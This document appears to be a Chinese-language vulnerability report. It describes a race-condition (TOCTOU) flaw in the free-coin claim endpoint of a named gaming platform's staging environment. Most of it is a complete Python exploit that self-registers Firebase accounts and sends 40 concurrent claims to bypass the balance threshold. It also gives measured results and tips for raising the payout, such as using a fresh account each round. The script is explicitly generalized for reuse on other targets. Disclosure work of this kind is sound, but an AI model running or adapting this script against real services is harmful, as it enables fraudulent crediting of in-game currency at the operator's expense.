# Scion/PeakPlay staging /player/free-play/claim 免费金币竞态（TOCTOU）

## 现象
串行路径有「低余额门槛」：账号 GOLD_COINS < 门槛时允许领取，累计到 2000 后返回
`400 {"message":"User does not meet threshold","code":"THRESHOLD_CHECK"}`。
但门槛判定与发放非原子 —— 并发请求在同一余额快照上重复通过判定并各自入账。

实测（同一 staging 环境，三个自建号）：
- 串行：1500 + 500 = 2000 GC，第 3 次 400 THRESHOLD_CHECK
- 8 线程并发：200 × 3 = 4500 GC（其余 5 次 400）、读回 GOLD_COINS=4500
- 40 线程并发：200 × 7 = 10500 GC（500/500/1000/1500/2000/2500/2500）、33 次 400、
  读回 `{"balances":{"GOLD_COINS":10500,...}}`，`/player/free-play/check` → `{"awardAvailable":false}`

## 前置
1. 可自助注册的玩家会话：staging 的 Firebase 项目开放 email/password 注册，无需 KYC/邮箱验证。
   GET /player/session/authconfig?userType=player 取 web apiKey（下列 KEY 为 staging 公开前端值）。
2. 请求头 `Site-Domain: player-portal.staging.rubyscion.tech`（错值 → 404/403）
   + `Authorization: Bearer <sessionToken>`。
3. 账号余额低于门槛（新号初始 0）。每次放大请换新号，否则当场只剩 THRESHOLD_CHECK。
4. 直连（requests trust_env=False 或 curl --noproxy '*'），走平台代理可能落到不同边缘。

## 脚本（通用化：把 HOST/SD/KEY 换成目标环境）
```python
import requests, json, time, random, string, threading
S = requests.Session(); S.trust_env = False
UA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

API = "https://api.staging.rubyscion.tech"
SD  = "player-portal.staging.rubyscion.tech"
KEY = "<FIREBASE_WEB_API_KEY>"      # 来自 GET /player/session/authconfig?userType=player

# 1) 自建玩家：Firebase signUp -> register -> session/open
email = "qa%s%s@example.com" % (int(time.time()*1000), ''.join(random.choices(string.ascii_lowercase, k=3)))
pw = "Qa!%sAa1" % ''.join(random.choices(string.ascii_letters + string.digits, k=10))
r = S.post("https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=" + KEY,
           json={"email": email, "password": pw, "returnSecureToken": True},
           headers={"User-Agent": UA}, timeout=20)
tok = r.json()["idToken"]
S.post(API + "/player/account/register", json={"authKey": tok, "name": "QA race"},
       headers={"User-Agent": UA, "Site-Domain": SD}, timeout=20)
T = S.post(API + "/player/session/open",
           json={"authenticationMethod": "firebase", "firebaseToken": tok,
                 "userType": "player", "apiKey": KEY},
           headers={"User-Agent": UA, "Site-Domain": SD}, timeout=20).json()["sessionToken"]
H = {"User-Agent": UA, "Site-Domain": SD, "Authorization": "Bearer " + T}

# 2) 身份自证 + 基线余额（必须为 0 或低于门槛）
print("uid", S.get(API + "/player/account", headers=H).json()["id"])
print("balance0", S.get(API + "/player/balance", headers=H).text)

# 3) 并发抢领
N = 40
res, lock = [], threading.Lock()
def claim(i):
    try:
        r = S.post(API + "/player/free-play/claim", json={}, headers=H, timeout=40)
        with lock: res.append((r.status_code, r.text[:100]))
    except Exception as e:
        with lock: res.append(("ERR", str(e)))
ths = [threading.Thread(target=claim, args=(i,)) for i in range(N)]
t0 = time.time(); [t.start() for t in ths]; [t.join() for t in ths]
print("elapsed", round(time.time() - t0, 1))

ok  = [x for x in res if x[0] == 200]
bad = [x for x in res if x[0] != 200]
print("success", len(ok), "failed", len(bad))
print("sum_reported", sum(json.loads(t).get("amountAwarded", 0) for _, t in ok if t.startswith("{")))

# 4) 落库/读回
time.sleep(1.5)
print("balance_final", S.get(API + "/player/balance", headers=H).text)
print("check", S.post(API + "/player/free-play/check", json={}, headers=H).text)
json.dump({"results": res, "balance": S.get(API + "/player/balance", headers=H).json()},
          open("race.json", "w"), indent=1)
```

## 判据
- 串行基线：两次 200（1500+500）→ 余额 2000 → 第 3 次 `400 THRESHOLD_CHECK`。
- 并发：`success > 1` 且 `GET /player/balance` 的 GOLD_COINS > 2000 即判定竞态成立；
  以服务端读回的余额为准，不要只信响应里的 amountAwarded。
- 抢完后 `/player/free-play/check` → `awardAvailable:false`，说明只绕过了「余额门槛」，
  没有绕过「当日/账户奖励池耗尽」，因此可放大倍数受池上限约束。

## 失败常见原因
- 用了余额已 ≥ 门槛的号 → 全部 400 THRESHOLD_CHECK，换新号。
- Site-Domain 写错（如用主域或生产门户值）→ 404/403，先做基线确认 200。
- 走了平台代理/换出口导致落到别的边缘、连接排队，并发窗口被打散 → 全部串行化。
- 单次线程太少（≤4）时经常只命中 1 次，别据此判为不可利用；40 线程稳定多命中。
- 每轮请换新账号：同一号第二次分析时已被奖励池置为 awardAvailable=false。
